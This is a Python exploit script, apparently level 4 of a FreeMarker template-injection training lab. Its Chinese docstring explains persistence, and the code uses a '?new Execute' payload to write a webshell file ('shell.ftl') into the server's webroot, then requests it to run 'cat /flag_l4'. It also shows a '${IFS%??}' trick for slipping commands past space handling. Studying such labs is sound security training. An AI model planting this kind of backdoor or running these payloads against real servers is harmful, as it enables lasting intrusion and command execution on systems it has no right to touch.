"""L4 · 写落地 shell，持久化执行（19180）

三步，每步都是独立的模板注入：

  1) 用 ?new Execute 执行 sh -c，把一段恶意 FTL 写到 webroot/shell.ftl
  2) 访问 /webroot/shell.ftl —— 服务端把落地文件当模板再渲染一次
  3) 落地文件里的 Execute 执行命令读 flag

为什么比 L2 危害更大？L2 是一次性注入，请求结束就没了；
L4 在磁盘留下一个可反复触发的后门，请求参数过滤根本管不到
一个已经落地的文件被读取执行——等价于 JSP webshell 被容器解析。

技术细节见 _util.py 的 write_shell_ftl()：Runtime.exec(String) 按空白分词，
不支持管道重定向，所以命令塞进一个字符串、用 ${IFS%??} 代替空格。

跑法：python3 04_persist.py
"""

import sys

from _util import VULN, exec_ftl, find_flag, get, render, write_shell_ftl

SHELL_URL = VULN + "/webroot/shell.ftl"


def main():
    print("L4 · VACUUM 风格持久化：写落地 FTL shell\n")

    # 落地文件里的内容：一次典型的 ?new Execute payload
    shell_content = exec_ftl('"cat /flag_l4"')
    print("  要写进 shell.ftl 的内容:")
    print("    %s\n" % shell_content)

    print("  [1/2] 用 Execute 把内容写到 /app/webroot/shell.ftl")
    write_tpl = write_shell_ftl(shell_content)
    r1 = render(VULN, write_tpl)
    if "ERR" in r1["rendered"]:
        print("        写文件失败: %s" % r1["rendered"][:200], file=sys.stderr)
        return 1
    print("        写入完成（Execute 无 stdout，回显为空）")

    print("  [2/2] 访问落地 shell: %s" % SHELL_URL)
    status, body = get(SHELL_URL)
    print("        HTTP %s: %s" % (status, body.strip()))

    flag = find_flag(body)
    if not flag:
        print("[-] 没在 shell 回显里找到 flag。", file=sys.stderr)
        return 1

    print("\n[+] L4 flag: %s" % flag)
    print("    落地文件在 freemarker-ssti/app/webroot/shell.ftl，可用编辑器打开。")
    print("    再访问一次 URL，flag 仍在 —— 这就是持久化的含义。\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
